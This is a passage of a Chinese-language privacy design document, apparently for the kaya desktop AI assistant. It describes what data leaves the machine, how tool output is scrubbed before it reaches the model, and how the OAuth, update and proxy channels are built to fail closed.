# kaya · Privacy First 设计

> **第一优先级是用户隐私,绝不把隐私信息报漏给 LLM。**
>
> 这是产品决策的起点,不是文档末尾的"安全提示"。所有
> 设计在写第一行代码前,先问一句:**"这条数据出去之后能不能撤回?"** 不能
> 撤回,就在出门前 redact 掉。

> **当前说明：kaya 桌面版仅提供 macOS Universal（Windows 版已下架）；下文中历史章节涉及 Windows 语义层或历史兼容演进的描述均为历史记录。**

---

## 1. 桌面 Chat 的权限范围

含本机 AGY 只读状态的桌面回合使用独立临时线程。该回合不使用共享记忆或工作区写入工具，助手回复和工具结果不进入共享会话。退出 AGY 后，后续普通对话可以继续使用原有持久线程。

普通本机 Chat 可以直接读写 `~/.kaya/` 中的一般文件 和当前已授权的项目。此范围包含普通配置、历史、审计记录与共享记忆。工作区命令不能访问宿主保护的配置和程序。工具结果和共享记忆可能随请求发给当前选择的模型。切换登录账号不隔离同一本机数据目录的记忆。受限入口继续使用下文的文件和命令检查。

Apple Silicon 版的托管 Codex 程序、自定义 Agent 目录和命令名配置分别保存在 `~/.kaya-host/agent-runtimes/codex/`、`~/.kaya-host/agents.d/` 和 `~/.kaya-host/agent-overrides.json`。工作区命令无法访问该目录。明确授权 Codex 访问项目时，宿主在 `~/.kaya-host/codex-grants/` 保存项目和授权信息的摘要。撤权会移除对应摘要，单独恢复项目数据库无法恢复授权。

Apple Silicon 版在系统钥匙串中将 API Key 与供应商及各协议地址绑定（`endpoint_v1`）。升级后尚无绑定的存量密钥可在首次模型库加载、概览或网关刷新时复用，并一次性自动回填绑定且封存完成水位；在设置页修改端点且原绑定仍有效时，会同步重签已有密钥。水位封存后残留、休眠、孤儿或降级迁移的无绑定密钥，以及与磁盘端点失配的绑定均会 fail-closed 拦截，请在模型库核对所有地址后重新输入密钥并保存。桌面 Chat、IM 与 CLI 共用 `~/.kaya-host/codex-memory/` 中的擦除代际和锁。恢复工作区文件不能重新授权清空前的请求。

本地命令及其子进程无法直接联网。远端 Git 及 GitHub 每次读写都要单独确认。用户确认与批准后首次目标复核共用 90 秒期限。复核通过即消费本次许可，后续准备和传输不再受确认时限约束。取消、回合归属或目标变化仍会停止操作。

确认推送会把所选提交及所需的历史对象发给显示的仓库，Git 对象按原内容发送。创建 PR 会发送确认框中的字段。凭据由宿主或系统 SSH 使用，确认不写入长期记忆或历史供后续复用。网络中断时写入结果可能未知。

### 界面与授权边界

设置集中持久配置,工具集中对象管理与记录;入口重组不增加权限或数据出口。
保存只提交当前编辑范围,不代为登录、同意上传、安装、迁移或授权。敏感草稿只在
所属组件内存中保留,导航只携带页面、对象 ID 和恢复焦点所需的非敏感身份。
「输出保护」中的工具输出与网关保护各自独立;「数据共享」中的使用情况统计与
用量上传也各自独立。登录不等于上传同意,未登录时不挂载上传控制。
安全审计、应用日志和网关隐私事件保留各自的查看与清理边界,没有统一清空动作。

---

## 2. 数据流:什么出机器、什么留本地

```
你的 Mac                                                          LLM endpoint
┌──────────────────────────────────────────────┐                ┌──────────────┐
│                                              │                │              │
│  ┌──────────┐   run_shell (独立子进程)        │                │              │
│  │ 真 zsh   │ ──────────────────────► [policy]│                │              │
│  │ (用户)   │                    │           │                │              │
│  └──────────┘                    │           │                │              │
│        ▲                         ▼           │                │              │
│        │  PTY 输出                [safety]   │                │              │
│        │  (LLM 是观察者)            │           │                │              │
│        │                           ▼           │                │              │
│        │                       [exec]          │                │              │
│        │                           │           │                │              │
│        │                           ▼           │                │              │
│        │                       [scrub]          │                │              │
│        │                           │           │                │              │
│  ┌──────────┐                      │           │   已脱敏的      │              │
│  │ Chat UI  │ ◄──── LLM 响应 ─────┘           │   请求体        │              │
│  │ (前端)   │ ────────────── invoke("llm_chat") ───────────────► │              │
│  └──────────┘                                  │                │              │
│      │                                         │                │              │
│      ▼                                         │                │              │
│  localStorage (UI 状态,reasoning 不存)         │                │              │
│  ~/.kaya/                            │                │              │
│    ├─ conversations/c_*.json (LLM 上下文)        │                │              │
│    ├─ audit/s_*/events-*.jsonl (审计)            │                │              │
│    └─ debug/s_*/turn-N.json (可选, dev-only)     │                │              │
└──────────────────────────────────────────────┘
```

会离开你的机器、去往 LLM 端点的**只有三样东西**:scrub 后的用户输入、
scrub 后的工具输出、scrub 后的 LLM 请求体。**API Key 本身**只发到 LLM 的
鉴权 header,不进 body;**Prompt 内容**是 scrubbing 后的内容,不是原始输入。
另:任务队列感知(perceive / report 回合)由 kaya **自采**的 git 只读摘要
在进 prompt 前同样先截断再过 Strict scrub(不经 policy gate,实现细节见
§7.10)——归入「scrub 后的 LLM 请求体」一类,不新增出口。

**粘贴图片(2026-10-02)**:Chat 里粘贴(Cmd+V)的图片经 canvas 重编码
(剥除 EXIF/GPS 等全部元数据 + 长边降采样至 1568px)后,**只随该回合发往
你当前选用的模型**——BYOK 链路经§7.11 本机统一模型网关转发至目标 provider
(网关携带 rig `image_base64` 多 part 出站，关闭或未就绪时 fail-closed 不直连),不经任何第三方中转;IM 渠道与 CLI 的图片构造点恒为空,镜像/远程
不会把图片带出去。图片字节走 `ChatArgs.images` 独立字段,**不进文本
guard / scrub 管道**(高熵 base64 与 secret 形态不可区分,进 guard 会被
误 redact 再截断——这是结构性原因,见 §4.2.1);**内置模型(yunhou `/chat`
代理)自 2026-12-16 起同样支持多模态图片**:图片经本机网关随该回合发往云猴
`/chat`(与文本同一出口、同一授权),**会出机**;服务端明确声明不支持看图
(`supports_vision=false`)时在入口拦截,未下发时本地目录只做正向确认、其余
警告放行。图片字节同样不进文本 guard / scrub 管道。会话字节预算
(`message_estimated_bytes`)计入图片,防会话上限被绕过。

发送带图消息时,图片还会以 0o600 暂存到 `~/.kaya/tmp-images/<chatSessionId>/`,
绝对路径写入该条消息的图片元数据供「发送给 agent」交接;`/new` 与启动时
清理该目录。它不进入消息持久化或审计,也不改变上面的外发口径。

**前端 live 预算(2026-11-12,内存修复)**:粘贴图片的 dataURL 在前端
按 **32 MiB live 预算**管理(`src/lib/imageBudget.ts`,按 `dataURL.length`
计 —— dataURL 为 ASCII,字符数即源字节数;这是确定性源字节账目,非
RSS/GC 断言)。账源保守合计 store 消息图片 + Composer 待发草稿 +
`lastSentImages`(在途 / 当前待重试源;交接窗口的重复计入是有意的
过度估计)。预算闸覆盖粘贴、发送、重试与错误横幅挂载 `retryImages`
等所有新增图片引用入口:超预算时先**淘汰最旧的合格终态消息图片 payload**
与不属于当前在途/待重试源的历史 `retryImages` 快照(整条清空,保留布尔
`retryHadImages` 让后续重试按「图片已丢失」拒绝)。保护源按每个受保护
dataUrl 的最新一份消息内引用判定,同 dataUrl 的更早历史副本不一起豁免;
待发草稿与当前在途/待重试源永不淘汰;淘汰只摘内存 dataURL 强引用,保留张数占位
(`imageCount` 不变)与「发送给 agent」所需的 `path` 元数据 —— **不动
Rust 会话图片**(模型上下文语义不变)、**不删 `tmp-images` 文件**(磁盘
生命周期口径不变);persist 仍由 `sanitizeMessageForPersist` 剥离
`images` / `retryImages` 大字段、只留 `imageCount` 与新增的布尔
`retryHadImages`,审计仍只有 mime/bytes 元信息。凑不够可淘汰对象时
**明确拒绝本次新增**(粘贴以 toast 明示原因;发送/重试/快照不落这笔
引用),绝不静默丢图。渲染侧为每图恒定
一个 IntersectionObserver 的**双向**可视门控(2026-11-12 fix round 1):
enter 挂全质量 `<img>`,exit 卸载恢复同尺寸轻量占位 —— RGBA 解码内存
有界于当前可视集,反复滚动不累积(单向「看过永不卸」会让解码膨胀绕过
32 MiB 源预算);无 objectURL、不远程拉图、不做列表虚拟化。

Codex 回合带图或携带交接摘要时，Kaya 在提交用户消息前先确认目标是
无落盘路径的临时线程。带图请求以固定协议的用户项回显计入 1 MiB 入站
硬上限，超过预算会在提交前被拒绝。文字追问仅在原临时线程仍存活且
会话、路由、权限和擦除代际匹配时延续该线程，沿用受限工具，不参与持久记忆。
图片和交接摘要不会转存到持久线程。普通持久线程可在隔离的 CODEX_HOME
保留 rollout。跨供应商交接仅使用能逐条核实授权作用域和擦除代际的可见正文。
首次模型响应确认接纳，成功提交后消耗来源。部分失败的来源暂留本进程供
同作用域、同代际重试，显式停止撤销所属领取。

出口固定、可审计;除上述三样外,仅存的其余出口是:

- **使用情况统计心跳**(默认开启,设置 → 数据共享 可关闭):登录状态下每 5 分钟
  向 yunhou 服务器上报一次 `{active_seconds, platform, app_version, local_date, occurred_at, client_event_id}`。
  不含对话内容、文件内容、昵称、邮箱等任何 PII(身份由登录 JWT 承载);
  未登录时不上报;用于 DAU/WAU/MAU 与使用时长等运营统计。
- **云端 Token 用量上传(默认关闭、显式 opt-in,2026-10-26)**:设置 →
  「数据共享」→「云端 Token 用量」经用户确认后开启,同意版本为
  `kaya-usage-upload-v2`。只上传按 UTC 小时或天聚合的用量桶(source +
  agent + 归一化 provider 键 + 模型 id + token 计数 + 请求次数)与设备注册
  四字段(随机设备 id、OS 家族、kaya 版本、consent 版本);不上传对话或
  工具内容。详见 §8「云端 Token 用量上传」。
- **远程访问(relay 中转,默认关、显式 opt-in,2026-09-15)**:启用后,
  桌面对话内容 / 运行中 agent 状态 / 授权审批经 yunhou relay 服务器中转
  到你的浏览器端,远程端与桌面看到的内容一致。relay 仅内存透传:不解析
  payload、不持久化任何帧、访问日志不含 payload;全程 WSS(TLS)。
  详见 §4.8。未启用时浏览器远程访问（SPA）出口不存在；关闭远程访问会立即停止浏览器远程访问，但若跨机协同（`peers.enabled`）仍处于开启状态，共享 relay 通道会仅为跨机协同继续保持连接，只有两者均关闭时才完全断连。
- **更新检查与一键更新(2026-10-01;2026-10-04 更新源改官网;2026-11-26 分通道更新)**:「检查更新」按用户所选更新通道(`stable` 默认 / `beta` 含 RC / `alpha`)向 kaya 官网匿名 GET 一份版本清单(`/api/kaya/desktop/latest`、`/api/kaya/desktop/beta/latest` 或 `/api/kaya/desktop/alpha/latest`,cn → yunhouai.com,intl → yhai.dev;仅在请求路径中体现通道名,不带登录态、不携带用户正文、设备标识或凭据);macOS 上点「下载并安装」后,从**官网**同一通道匿名 GET `latest.json`(`/downloads/kaya/latest.json`、`/downloads/kaya/beta/latest.json` 或 `/downloads/kaya/alpha/latest.json`,cn → www.yunhouai.com,intl → yhai.dev;不回退 Stable,也不经 GitHub),校验阶段准入、期望版本一致且 minisign 验签通过后才下载并替换本地 .app。两处都是只读下载,不上行任何内容;网络出口仍登记为 `Updates`,与 kaya 自建 HTTP 客户端同口径使用应用代理(关闭时显式直连,不读系统代理;代理不可用时 fail closed)。
- **BYOK 模型用量探测(2026-10-12,设置页重设计)**:设置 →「模型库」
  的条目状态卡会按条目的 base_url 向**该 provider 自己**的用量接口发
  只读 GET(目前覆盖 DeepSeek `/user/balance`、Moonshot
  `/v1/users/me/balance`、SiliconFlow `/v1/user/info`、OpenRouter
  `/api/v1/credits`)。边界:API key 只进 `Authorization: Bearer` header
  (由 Rust 从 keychain 读取,不出 Rust 进程);HTTP client 显式
  应用代理感知(关闭时显式直连,不读系统代理);host 不在适配表内的 provider
  **零外发**(不发请求,状态卡显示「不提供用量查询」);探测到的金额
  只回前端展示——不进审计 JSONL、不进 debug dump、不进 LLM 上下文,
  app_log 只记 `{provider_id, status}`(不记金额;2026-10-16 供应商分层
  起探测与记录都是 provider 级);用量缓存是会话级内存态
  (TTL 5min),不落盘、不随 persist 持久化。
- **OpenCode 会话路由头(2026-10-19)**:选择 OpenCode provider 时,
  Chat / CLI 请求按 OpenCode 官方契约附带 `x-opencode-session`(由
  Kaya conversation id 经 SHA-256 派生,同一会话跨回合稳定,不包含原始
  conversation id)与 `User-Agent: kaya`;这两个头只在 OpenCode base_url
  上注入,其他 BYOK provider 不携带。无 conversation 的一次性辅助调用
  使用随机 session 值;审计 / debug dump 不记录这些请求头。
- **供应商目录(2026-10-16,模型供应商分层):构建期快照,运行时零外发**。
  设置 →「模型库」「+ 添加供应商」的目录选择器数据来自
  `crates/kaya-core/data/provider_catalog.json`(models.dev 的蒸馏快照,
  `scripts/fetch-provider-catalog.mjs` 离线刷新、提交进 git)+ 本地手工
  覆盖层(`provider_catalog_overlay.toml`),两者**编译期内嵌**进二进制
  (`include_str!`,OnceLock 内存合并,`provider_catalog_list` 命令纯内存
  读取)——**app 运行时不向 models.dev 或任何静态供应商目录来源发任何请求**;
  目录只含公开的端点 URL 与模型 id 清单,无任何凭证。
- **模型列表发现（`/models`）**：只有在已保存的普通供应商详情页点击「查找在线模型」才向该供应商端点发送只读 GET。探测顺序为 chat → openai → anthropic，后者拼 `{base}/v1/models`，前两者拼 `{base}/models`。打开、保存、登录和重启不触发普通供应商在线查找；内嵌静态供应商/能力目录及 ChatGPT 订阅目录查询均为纯本地内存操作、零网络请求。云猴内置模型的授权目录（`GET /chat/models`）属于独立的已认证只读目录请求，仅在具备有效订阅/试用资格的内置模型相关时机（例如当前选中内置模型启动应用、打开模型切换器、在内置模型下挂起待发送图片、付费权益刷新成功或内置模型被上游拒绝后刷新目录）按需触发，仅携带登录鉴权头，不携带对话正文或待发送图片字节。内置目录解析边界及后续模型选择、持久化恢复与 `builtin:<model>` 路由/网关快照安装均执行前后端同构的模型标识准入校验（无首尾空白、首字符为 ASCII 字母数字、1..=128 受限 ASCII 字符 `[A-Za-z0-9._:/@-]`、无控制字符/`..`/`//`/URL scheme/查询串，并结合 Balanced 凭据脱敏规则与分隔边界扫描剔除顶层或嵌入的已知厂商密钥前缀、JWT 及含 `_`/`-` 的 URL-safe 高熵长不透明 token 形态，拒绝时不回显原值；疑似凭据形态的显示名回退为已校验模型 ID、供应商标签置空），防止异常目录标识进入 WebView、`localStorage`、网关请求事件或用量记录。
  - **鉴权与边界**:api_key 只进 `Authorization: Bearer`(chat/openai;
    无 key 的本地端点如 Ollama 省略)或 `x-api-key` + `anthropic-version`
    (api_key + anthropic)鉴权 header;**OAuth access token 在所有协议一律
    `Authorization: Bearer`**。凭据由 Rust 从 keychain 读取、不出 Rust 进程;
    HTTP client 显式 应用代理感知(关闭时显式直连,不读系统代理);**禁
    redirect**(3xx 不跟随,不把 key 带到 Location host);**10 秒**整体
    超时;响应体**流式有界读取,上限 2 MiB**(超限立即中止,不等完整
    body),解析只接受 `{data:[…]}` 形状且**只抽取校验后的模型 id**
    (trim、非空、≤200 字符、无控制字符),body 其余内容不进库、不进
    日志、不进 LLM 上下文。2026-10-22 起解析前**不再过 Strict scrub**
    (scrub 的高熵兜底会把 `claude-sonnet-4-20250514` 这类带日期戳的
    正常模型 id 涂改成 `[REDACTED:entropy-string]` 落库;隐私边界由
    「只取 id、零日志零上下文」维持)。OAuth provider 用
    `resolve_bearer` 解析 access token(未登录 / 已标定过期时在**发请求前**
    fail-closed,零网络;刷新瞬态失败按既有裁决回旧 token 再试一次,由上游
    401 兜底;token 只发往该供应商自己的 base_url);anthropic 本地缺 key
    同样 fail-closed;401/403 与其余非 2xx 一律**不读 body**,只落固定错误码。
  - **结果与日志**：只向当前编辑器返回校验后的候选 ID、时间和固定状态；完成前对照同一供应商的编辑版本与实际凭据摘要，陈旧结果拒绝交付。成功、失败或只用静态目录都不改库、备份、绑定或路由。API key、响应正文、候选列表和凭据摘要不进 app_log、审计、调试导出或 LLM 上下文；跳过疑似密钥 ID 时只记供应商 ID 与数量。只有显式保存才走原库事务，版本冲突不会写入；移除记录与本家模型同次保存，不含凭据。
- **供应商 OAuth 设备授权(2026-10-17,Phase 3;Kimi 已实现,真机验收
  待完成)**:设置 →「模型库」详情页的「登录」会向 **Kimi 官方授权服务
  `https://auth.kimi.com`** 发起 device code flow(RFC 8628):
  `POST /api/oauth/device_authorization` 领取 user_code + 验证 URL,随后按
  服务端间隔 `POST /api/oauth/token` 轮询直到批准 / 拒绝 / 过期;token 临期
  或上游 401 时用 refresh_token 在同一端点轮换。上屏验证 URL 取官方参考值
  `https://www.kimi.com/code/authorize_device`(**以真机响应为准**),在
  **系统浏览器**打开由用户批准。凭据数据面精确分三类:
  - **(a) 身份元数据**:只有公共 client_id 与四个 `X-Msh-*` 头
    (`Platform: kimi_cli`、kaya 包版本、固定设备名 `kaya-desktop`、
    每 provider 随机 UUID device id);**不发 hostname、不发设备型号 /
    OS 版本指纹**。
  - **(b) 协议参数**:轮询请求带 device_code、刷新请求带 refresh_token,
    两者另含 grant_type / client_id,作为 form 参数经 TLS 发往
    `auth.kimi.com`,**不发给任何其它方**。HTTP 使用应用代理(关闭时显式直连)、
    **禁 redirect**(绝不把参数跟去第三方 host)、单次请求 10 秒超时、
    响应体有界读取(64 KiB)、轮询循环 15 分钟 deadline(interval 夹取
    1–30 秒,`slow_down` 加 5 秒)。
  - **(c) token 原文**:access / refresh token 只存系统钥匙串与 Rust
    进程内存(§8),**不向前端 / IPC / 日志 / 审计 / debug dump 暴露**;
    UI 只拿 user_code + 验证 URL + 固定错误哨兵(`oauth_poll_*` /
    `oauth_begin_failed` / `oauth_token_persist_failed` 等,零上游 body
    回显)。
  出货目录里 **Kimi Coding Plan 声明可启动的 OAuth**(device flow,UI 有
  登录入口);**Anthropic 仍只声明 API Key**(oauth 块仅留位 coming,UI 不
  渲染其 OAuth 入口)。`provider_oauth_start` 对未开放 / 不可启动项在
  Rust 侧 fail-closed(零网络)。
- **供应商 OAuth 浏览器授权(2026-10-27;OpenAI ChatGPT 订阅 / Codex
  已实现,真机验收待完成)**:设置 →「模型库」详情页的「登录」对
  **OpenAI ChatGPT 订阅(Codex)** 目录条目走浏览器 Authorization Code +
  PKCE 流程,与上面的 Kimi device flow 是**两条独立 flow**(按目录声明的
  flow 分流,互不影响):
  - **(a) 授权面**:向 **Codex 官方授权服务 `https://auth.openai.com`**
    请求 `oauth/authorize`(public client `app_EMoamEEZ73f0CkXaXp7hrann`;
    scope `openid profile email offline_access api.connectors.read
    api.connectors.invoke`;额外参数 `id_token_add_organizations=true` /
    `codex_cli_simplified_flow=true` / `originator=codex_cli_rs`)。用户
    在**系统浏览器**里批准,授权码回到本机 **loopback 监听**(只绑
    `127.0.0.1`,端口只用官方登记的 1455 → 1457)。PKCE 用 S256;
    `state` 随机且**逐字校验**(失配即零 token 交换);回调最长等 15 分钟。
    等待是**循环**:只接受 `GET /auth/callback`,其余路径(favicon / 端口
    探测 / 错误路径)固定 404 后**继续等**(不得抢掉真回调);**state 先校验**
    —— 拒绝与缺 code 都不得绕过 state 闸。**失配是有界容忍的**
    (2026-10-28):loopback 端口对本机任意进程开放,「一次失配即终止」等于
    给本机任何程序一个一击打死正在进行的登录的开关;故少量失配(state 不
    匹配 / 旧会话回调 / 本机探测)只回固定失败页并继续等,连续失配达到
    上限(5 次)才 fail-closed。响应页只在 **state 通过且拿到 code** 时回
    200 成功页;失配 / 拒绝 / 缺 code 一律固定失败页 + **非 200**,零回显
    (`state` / `code` / `error_description` 都不进页面)。
  - **(b) 换 token 面**:授权码经 form(`grant_type=authorization_code` /
    `code` / `redirect_uri` / `client_id` / `code_verifier`)POST 到
    `https://auth.openai.com/oauth/token`;**refresh 同端点但用 JSON body**
    (`Content-Type: application/json`,键集 `grant_type=refresh_token` /
    `client_id` / `refresh_token`,**不带 scope** —— 与 Codex 官方一致)。
    HTTP 使用应用代理(关闭时显式直连)、**禁 redirect**、单次请求 10 秒超时、
    响应体有界读取(64 KiB)。
  - **(c) 凭据数据面**:access / refresh token 及可选 `account_id` 随包存系统
    钥匙串并用于 Rust 内存；**ID token 只在内存解析 `chatgpt_account_id`
    与 `exp`,解析完即丢弃**,绝不落盘 / 进 IPC / 进日志 / 进审计 /
    进 debug dump。授权码 / PKCE verifier / ID token **结构上不进 IPC**;
    `state` 与 `code_challenge` **只随授权 URL 的 query 上屏并交给系统浏览器**,
    没有独立 wire 字段,且不进日志 / 审计 / Debug(Debug 经 `debug_safe_url`
    去掉 query);回调 query 不记日志、不反射 `error_description`(固定 HTML 回包)。
  - **(d) 上游端点隔离**:ChatGPT 订阅的上游是
    **`https://chatgpt.com/backend-api/codex/responses`**(Codex 官方
    契约),**不是** `api.openai.com` —— 订阅 token 与 API Key 是两个产品,
    凭据绝不互发。目录里 `openai-chatgpt`(仅 OAuth)与 `openai`
    (仅 API Key)`https://api.openai.com/v1` **并存**,端点白名单在登录、
    落库、解析三处继续 fail-closed(订阅 token 只发 chatgpt.com)。
  - **(e) 账号身份头**:ChatGPT 上游要求额外的 `chatgpt-account-id` 头
    (从 ID token 的 `https://api.openai.com/auth` claims 解析)。该值随 token 包存系统 keychain，运行时作
    上游身份头在 **Rust 内存**里使用 —— **不进 IPC / 日志 / 审计 /
    debug dump**;出站前入站伪造的同名头被剥离(保留头表),模型库自定义
    头也不允许写它(防串账号)。缺账号身份 → 该路由按「无可用凭据」
    处理(fail-closed),绝不用空身份头发上游。
  - **(f) 模型清单**:ChatGPT backend **没有**本设计可依赖的 `/models`
    目录契约 —— **不猜路径**(在线发现对该条目**零网络**拒绝),模型清单走
    **编译期静态目录**(目录内嵌的 OpenAI 编码模型元数据)。
  出货目录里 **OpenAI ChatGPT 订阅(Codex)声明可启动的 OAuth**(浏览器
  flow,UI 有登录入口;oauth-only 条目实例化即默认 OAuth,认证方式选择器
  不渲染 API Key 项)。**OpenAI API Key 条目与 Anthropic 仍只声明
  API Key**。

**全部状态都在本机**:UI 状态在 `localStorage`,LLM 上下文 / 审计 / 调试
在 `~/.kaya/`。本机状态不自动云同步;使用情况统计心跳(见上)默认开启、
可在设置中关闭,内容仅限应用存活时长 / 平台 / 版本号;经明确同意的
云端 Token 用量上传是独立 opt-in 通道。

**默认模型来源(round-138, 2026-08-04；旧版客户端裁剪已解除)的数据出口**:kaya 出厂默认走
**内置模型**(yunhou `/chat` 代理)—— 脱敏后的对话内容经你的登录令牌
(JWT)发往 **yunhou 第一方服务器**,由服务端持 DeepSeek key 代答。旧版客户端
曾在发送前按服务端限额裁剪消息条数 / 每条字节 / 总字节上限(超限丢最早历史);
该客户端人为硬裁剪已解除,当前消息、system 内容与工具列表完整送入,只保留
tool_call / tool 结果配对等协议结构修复。服务端仍可自行施加上下文与请求限额,
超限由服务端判定。登录令牌(refresh_token)只存在
macOS Keychain。改用 **Ollama**(本地推理)可做到推理与对话 / 工具内容零外发;登录后的使用情况心跳与经明确同意的云端 Token 用量上传是独立通道,不受 Provider 选择影响。改用 **OpenAI 兼容**
则内容发往你自选的服务商。本机状态存储仍无中心服务器 —— 但默认数据
**出口**经 yunhou 服务器,这是 round-138 起的变化,隐私定位需明确知情。

**应用内代理(2026-10-30；2026-11-02 增加分范围与分协议路由)的网络中间方边界**:设置 → 应用代理
一旦启用,kaya **自身**的出站请求默认全部(内置 Chat / BYOK / OpenAI
Responses / 审计 judge / OAuth / 模型目录与探活 / Tavily / usage 上报 / 官网更新清单
与 updater 下载 / 飞书 · Slack · 企微 · Remote 的 REST 与 WSS / 网关的
远端上游)先连到**你指定的代理服务器**。代理运营方因此可能看到这些
连接的目标主机、时序和 TLS 之外可见的元数据 —— 这是用户自己选择的
网络中间方,kaya 的 5 道关卡不改变这一事实,也不为其背书。边界如下:

- **不碰 Shell**:应用设置绝不写 `HTTP_PROXY` / `HTTPS_PROXY` /
  `ALL_PROXY` / `NO_PROXY` 及大小写变体,不写 shell profile,不改
  `CommandBuilder.env` / PTY 启动参数 / `run_shell` 的 env 快照。
  Terminal、PTY 里手动起的命令、LLM `run_shell` 子进程以及用户在终端中
  启动的 coding agent **完全不受影响**;要在 Terminal 里走代理,仍需
  用户自己 `export`(设置页有明示提示)。`run_shell` 子进程看到的
  proxy 变量永远来自用户自己的 Shell 快照。
- **回环恒直连**:`localhost`、`127.0.0.1`、`::1` 是内置不可移除的
  直连规则;网关本地 listener、OAuth loopback listener、健康检查一律
  不经代理,防止本地服务流量进入代理。
- **bypass 保存校验**:只接受 hostname（可带前导点）、合法 IPv4 / IPv6
  （IPv6 可带方括号）或有效 CIDR；拒绝 URL、userinfo、端口、路径、通配符、
  空条目与非法网段。reqwest 0.12 / 0.13 与 WebSocket 共用该校验,
  非法配置不能发布到代理运行态。
- **旧盘 bypass 兼容加载**:旧版本可能已把 URL、端口、路径、下划线、非
  ASCII 等非法条目写进 `proxy.json`。加载期**逐条忽略**这些条目、保留合法
  条目,绝不把非法条目解释成更宽的直连例外(被忽略的目标回到代理路径,
  方向安全);除用户显式直连范围外的所有出口不会因这一条历史遗留条目而
  整体不可用。加载不改写盘上用户配置,保存新配置仍严格拒绝非法项;
  诊断只记被忽略的**条数**,不记录任何原始内网主机名。被忽略的条数经既有
  代理配置快照(`legacy_bypass_ignored`)透出到设置页,显示零内容提示「已忽略 N
  条无法识别的直连例外,已回到代理路径」;原始条目 / 主机名绝不进 DTO、IPC、
  日志或 UI。用户显式保存按过滤后的列表整写,计数归零。
- **bypass 域名匹配**:域名条目同时匹配自身与子域；配置与目标域名有无单个根尾点
  等价。reqwest 0.12 / 0.13 同时匹配域名的有尾点和无尾点形态，与 WebSocket
  旁路一致；IP / CIDR 不增加尾点变体，未命中的域名仍按配置使用代理。
- **密码只进钥匙串**:代理密码 write-only,只存 OS keychain 内部共享键(通用 secret IPC 拒读写),
  永不写 `localStorage`、proxy.json、app_log、审计或 IPC 回显;
  设置快照对密码仅暴露存在性元数据(单端点 `has_password`,高级模式 `advanced_has_password` 三个布尔)。
  高级模式三个端点各有独立钥匙串槽位,互不复用、互不回显,并与 `proxy.json` 一样跨 variant 共享。
- **分协议端点**:默认仍是单个代理端点;开启高级模式后可同时保存 HTTP、HTTPS、SOCKS5
  三个独立端点(各自启用与认证)。每类目标优先使用专用端点;专用端点未启用时先回退
  SOCKS5,最后才借用另一类端点(HTTP 经 CONNECT 可承载 HTTPS,HTTPS 代理也可转发
  HTTP)。启用代理时至少需要一个端点,否则保存和启动均拒绝。端点缺失或连接失败都不会
  触发直连或改道回退。
- **代理应用范围**:模型、网关、账号、用量(Token 用量上传、心跳及它们自己发起的令牌刷新)、搜索、IM 渠道、
  远程访问、更新八类出口可分别选择走代理或显式直连。`direct_scopes` 只记录用户
  明确直连的范围,旧配置缺省为空(全部走代理);各业务自己发起的令牌刷新跟随
  该业务范围(模型 / 远程取票 / 用量),账号设置与后台账号刷新归账号范围;
  未选直连的范围不会因代理故障而自动改用直连。显式直连范围不读取系统代理、PAC 或进程 env;
  配置通过语义校验且启动第二份快照复核未变时,已确认的直连范围不受代理凭据不可用影响;
  配置无法解析、保存提交不确定或启动快照已变化时无法确认例外,全部范围 fail closed。
- **故障不回退直连(fail closed)**:对选择走代理的范围,配置损坏、启用认证时 keychain 读取失败或
  启动读取超时,运行态置为不可用并返回固定脱敏文案
  (`proxy unavailable: check proxy settings in the app`),**绝不**
  自动改用直连 —— 否则会出现「以为走了代理、实际明连」的隐私意外。
  连接代理失败也返回网络错误,不重试直连。只有启动配置通过语义校验、第二份快照复核未变
  且用户提前明确设为直连的范围不受代理凭据不可用影响。代理关闭时是显式直连,不读取系统代理、PAC 或进程 env;
  保留的认证草稿不触发启动keychain读取。
- **凭据事务与控制面**:`proxy.json`仅含非敏感配置;密码修改前先原子持久化
  `proxy.pending.json`(随机revision + pending,无凭据),配置提交或密码确认回滚后
  才解除pending。中断/回滚失败后启用认证会拒用现存密码,须显式重新输入;
  关闭代理可保留不确定标记并直连。`proxy.json`、`proxy.pending.json`、
  `proxy.lock`及点后缀临时/备份变体全部进入Rust/TS控制面拒写闸,可信下载和
  重定向也不能改变代理端点、密码事务或锁文件。
  Get/Set快照的`revision`只覆盖同一份公开配置与事务标记,不包含密码或
  secret hash;认证Keep在文件锁内、读取密码之前核对`expected_revision`,
  旧/缺来源拒绝并要求重载或显式新密码。来源匹配时仍允许编辑端点后空密码保留;
  旧来源的关闭/未认证Keep先落并保留pending,防止之后启用时误用另一实例的密码。
  来源不确定但已通过显式密码变更修复时,保存会清除所有其它Keep槽位(包括另一模式)后再解除pending,
  使下次启动恢复可用,同时避免以后启用端点时复用未确认密码;任何密码回滚失败均保留pending。
  最终marker即使rename已生效后才报错也将本进程置Unavailable。设置页显示磁盘
  快照,`needs_apply`按同一Ready快照携带的来源版本判定;另一实例提交或同配置
  换密码均显示待应用,保存成功直接返回新版本,失败后不宣称草稿已应用。
- **启动与设置可用性**:启动整个代理读取最多5s;元数据/保存前旧密码读取最多2s。
  OS读取为单飞,超时后不再派重复读取线程;启动等待时不持代理文件锁/保存锁,
  用户仍能关闭代理。迟到读取不能发布运行态,正常返回也须复核配置、随机
  revision和runtime generation。OS Keychain写入仍由系统授权控制,没有强制中止保证。
- **新请求即时生效**:包括工具循环后续请求、401强刷重放、429等待后重试及更新器
  check之后的download,每次实际发送前均取当前代理;已发出的响应可以继续完成。
  所有client缓存先取得缓存锁再读代理代次,同锁完成检查/构建/回填/返回,
  包括网关上游、Cloud upload、Slack、OpenAI与飞书,同步锁竞争也不会匹配旧代次。
  长期持有的OpenAI兼容provider逐stream_chat刷新transport,保留会话头。Slack的
  网络/429退避和auth.test后的连接协商都现取client。飞书自建应用的token/cache
  锁等待、取token后的消息create/PATCH、平台连续自检均重新选择出口;缓存与TTL
  保留。消息create为窄REST,不进入SDK的商店app_ticket隐式请求;10012作为业务失败。
- **不降级 TLS**:不提供「忽略证书错误」开关。当前 WebSocket 与
  reqwest 0.12 使用内嵌 webpki-roots,reqwest 0.13 使用
  rustls-platform-verifier 按平台信任校验。应用未提供额外 CA 配置;
  仅将企业 MITM / 自签代理 CA 装入 OS 信任库不能让 WebSocket / 0.12
  信任它,这些连接仍严格校验证书并拒绝不受信证书。
- **错误面脱敏**:错误文案只含协议 / 主机 / 端口 / 失败类别,不含
  密码、完整认证 URL 或 `Proxy-Authorization`;代理配置、密码与失败
  **不写** app_log / 审计 / 调试捕获(代理层没有任何日志出口)。
- **网关**:只代理**远端上游**;网关本地入口与 `/health` 无出站。

代理控制面拒写规则由Rust policy与TS replay双镜像维护;macOS/Windows比较忽略大小写,
